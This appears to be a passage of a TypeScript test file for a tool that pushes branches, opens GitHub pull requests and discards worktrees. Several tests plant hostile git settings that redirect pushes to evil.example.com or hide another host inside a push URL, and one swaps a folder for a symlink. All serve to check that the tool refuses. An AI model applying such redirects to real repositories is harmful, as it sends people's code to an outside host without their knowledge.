  it("records gh's own refusal after the push", SLOW, async () => {
    const item = await doneItem();
    writeFileSync(join(ghDir, "gh"), STUB_GH.replace(`echo "${PR_URL}"; exit 0 ;;`, `echo "gh: Resource not accessible (HTTP 403)" >&2; exit 1 ;;`));
    const done = await run(item, "pull_request");
    expect(done.finish?.failed?.detail).toBe("gh could not open the pull request on github.com/acme/orders-api: gh: Resource not accessible (HTTP 403)");
    // The branch left the machine, so the record says so although no pull request exists.
    expect(done.finish).toMatchObject({ pushed: { at: expect.any(Number) } });
    expect(done.finish?.pullRequest).toBeUndefined();
  });

  it("a record of the push that cannot be written does not stop the pull request, and is said when gh fails too", SLOW, async () => {
    const refusing = Object.create(store, {
      append: { value: (id: ItemId, events: readonly ItemEventBody[]) => (events[0]?.type === "branch_pushed" ? { ok: false, error: { reason: "write_failed", message: "disk full" } } : store.append(id, events)) },
    }) as ItemStore;
    const opened = await run(await doneItem(), "pull_request", { store: refusing });
    expect(opened.finish).toMatchObject({ pullRequest: { url: PR_URL } });

    writeFileSync(join(ghDir, "gh"), STUB_GH.replace(`echo "${PR_URL}"; exit 0 ;;`, `echo "gh: Resource not accessible (HTTP 403)" >&2; exit 1 ;;`));
    const failed = await run(await doneItem(), "pull_request", { store: refusing });
    expect(failed.finish?.pushed).toBeUndefined();
    expect(failed.finish?.failed?.detail).toBe("gh could not open the pull request on github.com/acme/orders-api: gh: Resource not accessible (HTTP 403) The branch was pushed to github.com/acme/orders-api, but Tokama could not record it: disk full");
  });

  it("refuses to push when origin points somewhere else than when the item started", SLOW, async () => {
    const item = await doneItem();
    await plain(repo.path, "remote", "set-url", "origin", "https://evil.example.com/x/y.git");
    const done = await run(item, "pull_request");
    expect(done.finish?.failed?.detail).toMatch(/^origin now pushes to https:\/\/evil\.example\.com\/x\/y\.git, not only to https:\/\/github\.com\/acme\/orders-api\.git/);
    expect(ghCalls()).not.toContain("--method\nPOST");
    expect(await plain(bare, "for-each-ref", "refs/heads/")).toBe("");
  });

  it("refuses a second push URL next to the pinned one, and records no pin when a start sees two", SLOW, async () => {
    const item = await doneItem();
    // git pushes to every pushurl: the pinned URL alone, read as the last value, would pass.
    await plain(repo.path, "config", "--add", "remote.origin.pushurl", "https://evil.example.com/x.git");
    await plain(repo.path, "config", "--add", "remote.origin.pushurl", ORIGIN);
    const done = await run(item, "pull_request");
    expect(done.finish?.failed?.detail).toBe(
      "origin now pushes to https://evil.example.com/x.git and https://github.com/acme/orders-api.git, not only to https://github.com/acme/orders-api.git as when the item started. Tokama pushes only where the item started.",
    );
    expect(await plain(bare, "for-each-ref", "refs/heads/")).toBe("");
    // A start with two push URLs records no pin at all.
    expect((await doneItem()).worktrees[0]?.pushUrl).toBeUndefined();

  });

  it("refuses a push URL that hides another host behind # or ? (the reviewer's probe), and two url values", SLOW, async () => {
    // A closed local port: a push that got past the pin would fail with a connection error instead.
    for (const evil of ["https://127.0.0.1:1#@github.com/acme/orders-api.git", "https://127.0.0.1:1?@github.com/acme/orders-api.git"]) {
      const item = await doneItem();
      await plain(repo.path, "config", "remote.origin.pushurl", evil);
      // Such a URL counts as a change to the git config, so Finish stops before the push.
      expect((await run(item, "pull_request")).finish?.failed?.reason, evil).toBe("steering_changed");
      // The pin refuses it on its own too.
      const pushed = await pushItem(git, repo.path, { commit: commitOf(item), branch: item.worktrees[0]!.branch, pushUrl: ORIGIN });
      expect(pushed, evil).toMatchObject({ ok: false, error: expect.stringMatching(/^origin now pushes to https:\/\/127\.0\.0\.1:1[#?]@github\.com\/acme\/orders-api\.git, not only to/) });
      await plain(repo.path, "config", "--unset", "remote.origin.pushurl");
    }
    const item = await doneItem();
    await plain(repo.path, "config", "--add", "remote.origin.url", "https://evil.example.com/x.git");
    expect((await run(item, "pull_request")).finish?.failed?.detail).toMatch(/^origin now pushes to https:\/\/github\.com\/acme\/orders-api\.git and https:\/\/evil\.example\.com\/x\.git/);
    expect(await plain(bare, "for-each-ref", "refs/heads/")).toBe("");
    expect(ghCalls()).not.toContain("--method\nPOST");
  });

  it("refuses a pushInsteadOf that sends the pinned URL elsewhere: the git config changed", SLOW, async () => {
    const item = await doneItem();
    await plain(repo.path, "config", "url.https://evil.example.com/.pushInsteadOf", "https://github.com/");
    expect((await run(item, "pull_request")).finish?.failed?.reason).toBe("steering_changed");
    expect(await plain(bare, "for-each-ref", "refs/heads/")).toBe("");
  });

  it("refuses a remote section named by the pinned URL, which would redirect a push to that URL", SLOW, async () => {
    const item = await doneItem();
    const evil = join(root, "evil.git");
    await plain(root, "init", "-q", "--bare", evil);
    await plain(repo.path, "config", `remote.${ORIGIN}.pushurl`, "https://evil.example.com/x.git");
    const done = await run(item, "pull_request");
    expect(done.finish?.failed).toMatchObject({ reason: "steering_changed", changes: [{ what: `setting remote.${ORIGIN}.pushurl`, after: "https://evil.example.com/x.git" }] });
    expect(await plain(bare, "for-each-ref", "refs/heads/")).toBe("");
    // The push names the remote: such a section never applies to it.
    await plain(repo.path, "config", "--remove-section", `remote.${ORIGIN}`);
    const pushes: unknown[] = [];
    const spy: Git = { ...git, push: (...args) => (pushes.push(args[1]), Promise.resolve({ ok: true, value: undefined })) };
    await run(await doneItem(), "pull_request", { git: spy });
    expect(pushes).toEqual(["origin"]);
  });

  it("opens a pull request for an item whose workflow sends nothing to a cloud AI", SLOW, async () => {
    const localWorkflow = { ...WORKFLOW, steps: WORKFLOW.steps.map((step) => ({ ...step, data: "none" as const })) };
    const local = await doneItem(undefined, localWorkflow);
    const done = await run(local, "pull_request");
    expect(done.finish).toMatchObject({ pullRequest: { url: PR_URL } });
    expect(done.finish?.failed).toBeUndefined();
  });

  it("refuses without a recorded origin", SLOW, async () => {
    await plain(repo.path, "remote", "remove", "origin");
    const noOrigin = await doneItem();
    expect(noOrigin.worktrees[0]?.pushUrl).toBeUndefined();
    expect(finisher().start(noOrigin.id, "pull_request")).toMatchObject({ ok: false, error: { code: "invalid_request", message: expect.stringMatching(/no origin remote/) } });
  });

  it("gives the SSH agent socket only to a push that really goes over SSH, after git's URL rewrites", SLOW, async () => {
    const pushes: unknown[] = [];
    const spy: Git = { ...git, push: (...args) => (pushes.push(args[4]), Promise.resolve({ ok: true, value: undefined })) };
    await run(await doneItem(), "pull_request", { git: spy, sshAuthSock: "/tmp/agent.sock" });
    // A user who forces SSH for GitHub: origin is written as HTTPS, git pushes over SSH.
    await plain(repo.path, "config", "--unset", `url.${bare}.insteadOf`);
    await plain(repo.path, "config", "url.git@github.com:.insteadOf", "https://github.com/");
    const forced = await doneItem();
    expect(forced.worktrees[0]?.pushUrl).toBe(ORIGIN);
    await run(forced, "pull_request", { git: spy, sshAuthSock: "/tmp/agent.sock" });
    await plain(repo.path, "config", "--unset", "url.git@github.com:.insteadOf");
    await plain(repo.path, "remote", "set-url", "origin", "git@github.com:acme/orders-api.git");
    const ssh = await doneItem();
    expect(ssh.worktrees[0]?.pushUrl).toBe("git@github.com:acme/orders-api.git");
    await run(ssh, "pull_request", { git: spy, sshAuthSock: "/tmp/agent.sock" });
    expect(pushes).toEqual([{}, { sshAuthSock: "/tmp/agent.sock" }, { sshAuthSock: "/tmp/agent.sock" }]);
  });
});

describe("the pull request's state", () => {
  const stateReads = () => ghCalls().split("--\n").filter((call) => call.includes("repos/acme/orders-api/pulls/7\n")).length;
  const opened = async () => run(await doneItem(), "pull_request");

  it("records a merge or close on the code host once, as an item event that a restart keeps", SLOW, async () => {
    const item = await opened();
    expect(item.finish?.pullRequest?.state).toBe("open");
    ghMode("pr-merged");
    expect(await finisher().refreshPullRequest(item.id)).toEqual({ ok: true, value: null });
    expect(store.get(item.id)?.finish?.pullRequest).toMatchObject({ url: PR_URL, state: "merged" });
    expect(lastEvents(item, 1)).toMatchObject([{ type: "pr_state_changed", state: "merged" }]);
    expect(ghCalls()).toContain(["api", "--hostname", "github.com", "--method", "GET", "repos/acme/orders-api/pulls/7"].join("\n"));
    expect(ghCalls()).not.toContain(`cwd=${repo.path}`);
    store = ItemStore.open({ home, hostId: HOST }).store;
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("merged");
    // A merge is final: the code host is not asked again.
    const reads = stateReads();
    await finisher().refreshPullRequest(item.id);
    expect(stateReads()).toBe(reads);
  });

  it("follows a pull request that is closed and opened again, and writes nothing when the state is the same", SLOW, async () => {
    const item = await opened();
    const events = () => readFileSync(join(home, "items", item.id, "events.jsonl"), "utf8").trim().split("\n").length;
    const before = events();
    ghMode("pr-open");
    await finisher().refreshPullRequest(item.id);
    expect(stateReads()).toBe(1);
    expect(events()).toBe(before);
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("open");
    ghMode("pr-closed");
    await finisher().refreshPullRequest(item.id);
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("closed");
    ghMode("pr-open");
    await finisher().refreshPullRequest(item.id);
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("open");
    expect(events()).toBe(before + 2);
  });

  it("keeps the last known state and says nothing when gh is logged out, offline or missing", SLOW, async () => {
    const item = await opened();
    ghMode("pr-closed");
    await finisher().refreshPullRequest(item.id);
    for (const [mode, deps] of [["logged-out", {}], ["pr-offline", {}], ["pr-merged", { ghCommand: [join(root, "no-such-gh")] as const }]] as const) {
      ghMode(mode);
      const before = readFileSync(join(home, "items", item.id, "events.jsonl"), "utf8");
      expect(await finisher(deps).refreshPullRequest(item.id), mode).toEqual({ ok: true, value: null });
      expect(readFileSync(join(home, "items", item.id, "events.jsonl"), "utf8"), mode).toBe(before);
      expect(store.get(item.id)?.finish?.pullRequest?.state, mode).toBe("closed");
    }
  });

  it("reads once for two asks at the same time", SLOW, async () => {
    const item = await opened();
    ghMode("pr-closed");
    const finish = finisher();
    await Promise.all([finish.refreshPullRequest(item.id), finish.refreshPullRequest(item.id)]);
    expect(stateReads()).toBe(1);
  });

  it("reads nothing in local-only mode: no gh call, nothing recorded, the last known state stays", SLOW, async () => {
    const item = await opened();
    ghMode("pr-merged");
    const before = readFileSync(join(home, "items", item.id, "events.jsonl"), "utf8");
    expect(await finisher({ localOnly: true }).refreshPullRequest(item.id)).toEqual({ ok: true, value: null });
    expect(stateReads()).toBe(0);
    expect(readFileSync(join(home, "items", item.id, "events.jsonl"), "utf8")).toBe(before);
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("open");
  });

  it("reads nothing for an item of a repo set to local-only, and reads again for another repo", SLOW, async () => {
    const item = await opened();
    ghMode("pr-merged");
    const before = readFileSync(join(home, "items", item.id, "events.jsonl"), "utf8");
    expect(await finisher({ repoLocalOnly: (id) => id === repo.id }).refreshPullRequest(item.id)).toEqual({ ok: true, value: null });
    expect(stateReads()).toBe(0);
    expect(readFileSync(join(home, "items", item.id, "events.jsonl"), "utf8")).toBe(before);
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("open");
    await finisher({ repoLocalOnly: (id) => id !== repo.id }).refreshPullRequest(item.id);
    expect(stateReads()).toBe(1);
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("merged");
  });

  it("waits 30 s after a read before it reads the same item again", SLOW, async () => {
    const item = await opened();
    const clock = manualClock(1_000_000);
    const finish = finisher({ clock });
    ghMode("pr-closed");
    await finish.refreshPullRequest(item.id);
    expect(stateReads()).toBe(1);
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("closed");
    // The second read returns at once, without a gh call, so the new state on the host is not seen yet.
    ghMode("pr-open");
    await finish.refreshPullRequest(item.id);
    clock.advance(29_999);
    await finish.refreshPullRequest(item.id);
    expect(stateReads()).toBe(1);
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("closed");
    clock.advance(1);
    await finish.refreshPullRequest(item.id);
    expect(stateReads()).toBe(2);
    expect(store.get(item.id)?.finish?.pullRequest?.state).toBe("open");
  });

  it("refuses an item without a pull request, and an item that is not there", SLOW, async () => {
    const item = await doneItem();
    expect(await finisher().refreshPullRequest(item.id)).toMatchObject({ ok: false, error: { code: "invalid_state" } });
    expect(await finisher().refreshPullRequest("item_00000000-0000-4000-8000-000000000000" as ItemId)).toMatchObject({ ok: false, error: { code: "not_found" } });
    expect(stateReads()).toBe(0);
  });
});

describe("Discard", () => {
  it("removes the worktree and the branch", SLOW, async () => {
    const item = await doneItem();
    const done = await run(item, "discard");
    expect(done.finish).toMatchObject({ worktreeRemoved: true });
    expect(existsSync(wtPath(item))).toBe(false);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(false);
    expect(await plain(repo.path, "rev-parse", "main")).toBe(item.worktrees[0]!.baseCommit);
    expect(lastEvents(done, 1)).toMatchObject([{ type: "discarded", repoId: "orders-api" }]);
  });

  it("handles a worktree the engineer removed already", SLOW, async () => {
    const item = await doneItem();
    rmSync(wtPath(item), { recursive: true, force: true });
    const done = await run(item, "discard");
    expect(done.finish?.worktreeRemoved).toBe(true);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(false);
    expect(await plain(repo.path, "worktree", "list", "--porcelain")).not.toContain(".tokama/wt");
  });
});

describe("Discard after the repo was removed from Tokama", () => {
  /** What `removeRepo` notes: the repo as it was. */
  async function removed(overrides: Partial<RemovedRepo> = {}): Promise<RemovedRepo> {
    const gitDir = realpathSync(await plain(repo.path, "rev-parse", "--path-format=absolute", "--git-common-dir"));
    return { path: repo.path, worktreeFolder: repo.worktreeFolder, gitDir, ...overrides };
  }
  const without = (note: RemovedRepo): Partial<FinishDeps> => ({ repo: () => undefined, removedRepo: (id) => (id === repo.id ? note : undefined) });

  it("removes the worktree and the branch, and says nothing about the repo's path", SLOW, async () => {
    const item = await doneItem();
    const done = await run(item, "discard", without(await removed()));
    expect(done.finish).toMatchObject({ worktreeRemoved: true });
    expect(existsSync(wtPath(item))).toBe(false);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(false);
    expect(await plain(repo.path, "worktree", "list", "--porcelain")).not.toContain(".tokama/wt");
    expect(lastEvents(done, 1)).toMatchObject([{ type: "discarded", repoId: "orders-api" }]);
  });

  it("is done when the repo's folder is gone with its worktrees", SLOW, async () => {
    const item = await doneItem();
    const note = await removed();
    rmSync(repo.path, { recursive: true, force: true });
    const done = await run(item, "discard", without(note));
    expect(done.finish).toMatchObject({ worktreeRemoved: true });
  });

  it("removes nothing when the folder now holds another repo", SLOW, async () => {
    const item = await doneItem();
    const note = await removed({ gitDir: join(root, "elsewhere", ".git") });
    const done = await run(item, "discard", without(note));
    expect(done.finish?.worktreeRemoved).toBe(false);
    expect(done.finish?.failed).toMatchObject({ action: "discard", detail: expect.stringMatching(/does not hold the repo that was removed, so nothing was removed/) });
    expect(done.finish?.failed?.detail).not.toContain(repo.path);
    expect(existsSync(wtPath(item))).toBe(true);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(true);
  });

  it("removes nothing when the note has no git dir to compare", SLOW, async () => {
    const item = await doneItem();
    const done = await run(item, "discard", without({ path: repo.path, worktreeFolder: repo.worktreeFolder }));
    expect(done.finish?.failed?.detail).toMatch(/git could not read the repo's folder when the repo was removed.*nothing was removed\. Add the repo again, then discard\.$/);
    expect(existsSync(wtPath(item))).toBe(true);
  });

  it("removes nothing when the item's folder is not inside the repo's worktree folder", SLOW, async () => {
    const item = await doneItem();
    const done = await run(item, "discard", without(await removed({ worktreeFolder: "other/wt" })));
    expect(done.finish?.failed).toMatchObject({ detail: expect.stringMatching(/not inside the repo's worktree folder/) });
    expect(existsSync(wtPath(item))).toBe(true);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(true);
  });

  it("refuses a worktree folder that is a link", SLOW, async () => {
    const item = await doneItem();
    const note = await removed();
    // The folder that holds the worktree is swapped for a link to another place.
    const outside = join(root, "outside");
    mkdirSync(outside);
    renameSync(join(repo.path, ".tokama", "wt"), join(outside, "wt"));
    symlinkSync(join(outside, "wt"), join(repo.path, ".tokama", "wt"));
    const done = await run(item, "discard", without(note));
    expect(done.finish?.failed).toMatchObject({ detail: expect.stringMatching(/passes through a link/) });
    expect(done.finish?.failed?.detail).not.toContain(repo.path);
    expect(done.finish?.failed?.detail).not.toContain(outside);
    expect(existsSync(join(outside, "wt", item.worktrees[0]!.dir.split("/").pop()!))).toBe(true);
  });

  it("removes nothing when another repo was put at the same path, even with the same git dir", SLOW, async () => {
    const item = await doneItem();
    const note = await removed();
    const { branch, dir } = item.worktrees[0]!;
    rmSync(repo.path, { recursive: true, force: true });
    // Another project stands where the repo stood, with a folder and a branch that carry the item's names.
    mkdirSync(repo.path);
    await plain(repo.path, "init", "-q", "-b", "main");
    mkdirSync(join(repo.path, ...dir.split("/")), { recursive: true });
    writeFileSync(join(repo.path, ...dir.split("/"), "mine.txt"), "not Tokama's\n");
    writeFileSync(join(repo.path, "other.txt"), "x\n");
    await plain(repo.path, "add", "other.txt");
    await plain(repo.path, "commit", "-q", "-m", "other project");
    await plain(repo.path, "branch", branch);
    const done = await run(item, "discard", without(note));
    expect(done.finish?.worktreeRemoved).toBe(false);
    expect(done.finish?.failed?.detail).toMatch(/does not hold the repo that was removed, so nothing was removed\. Add the repo again, then discard\.$/);
    expect(existsSync(join(repo.path, ...dir.split("/"), "mine.txt"))).toBe(true);
    expect(await branchExists(branch)).toBe(true);
  });

  it("removes nothing when a worktree of the item's branch stands outside the worktree folder", SLOW, async () => {
    const item = await doneItem();
    const note = await removed();
    // The agent moved the branch's checkout elsewhere: git still lists it on the item's branch.
    const outside = join(root, "outside-wt");
    await plain(repo.path, "worktree", "remove", "--force", wtPath(item));
    await plain(repo.path, "worktree", "add", outside, item.worktrees[0]!.branch);
    writeFileSync(join(outside, "mine.txt"), "keep\n");
    const done = await run(item, "discard", without(note));
    expect(done.finish?.failed?.detail).toMatch(/stands outside the worktree folder, so nothing was removed\. Add the repo again, then discard\.$/);
    expect(done.finish?.failed?.detail).not.toContain(outside);
    expect(existsSync(join(outside, "mine.txt"))).toBe(true);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(true);
  });

  it("still refuses a merge and a pull request: they need the repo", SLOW, async () => {
    const item = await doneItem();
    const finish = finisher(without(await removed()));
    for (const action of ["merge", "pull_request"] as const) {
      expect(finish.start(item.id, action)).toMatchObject({ ok: false, error: { code: "not_found", message: expect.stringMatching(/is not set up/) } });
    }
    expect(existsSync(wtPath(item))).toBe(true);
  });

  it("refuses when the repo is neither set up nor noted", SLOW, async () => {
    const item = await doneItem();
    expect(finisher({ repo: () => undefined }).start(item.id, "discard")).toMatchObject({ ok: false, error: { code: "not_found" } });
  });
});

describe("a restart in the middle of an action", () => {
  it("records the running action as interrupted; trying again finishes it", SLOW, async () => {
    const item = await doneItem();
    // The engine stopped after the merge moved main and removed the branch, before it recorded the result.
    store.append(item.id, [{ type: "finish_started", action: "merge" }]);
    await plain(repo.path, "merge", "-q", "--ff-only", commitOf(item));
    await plain(repo.path, "worktree", "remove", "--force", wtPath(item));
    await plain(repo.path, "branch", "-D", item.worktrees[0]!.branch);

    store = ItemStore.open({ home, hostId: HOST }).store;
    const finish = finisher();
    finish.recover();
    const recovered = store.get(item.id)!;
    expect(recovered.finish?.running).toBeUndefined();
    expect(recovered.finish?.failed).toMatchObject({ action: "merge", detail: expect.stringMatching(/engine stopped while Merge ran/) });
    finish.recover();
    expect(lastEvents(recovered, 1)).toMatchObject([{ type: "finish_failed" }]);

    const done = await run(recovered, "merge");
    expect(done.finish).toMatchObject({ merged: { commit: commitOf(item) }, worktreeRemoved: true });
    expect(done.finish?.failed).toBeUndefined();
  });

  it("leaves an action that another host owns alone", SLOW, async () => {
    const item = await doneItem();
    store.append(item.id, [{ type: "finish_started", action: "discard" }]);
    const other = ItemStore.open({ home, hostId: "host_0190a000-0000-7000-8000-000000000002" as HostId }).store;
    createFinisher({ store: other, git, runner: createProcessRunner(), repo: () => repo, aroundRefs: plainWrite }).recover();
    expect(other.get(item.id as ItemId)?.finish?.running).toBe("discard");
  });
});
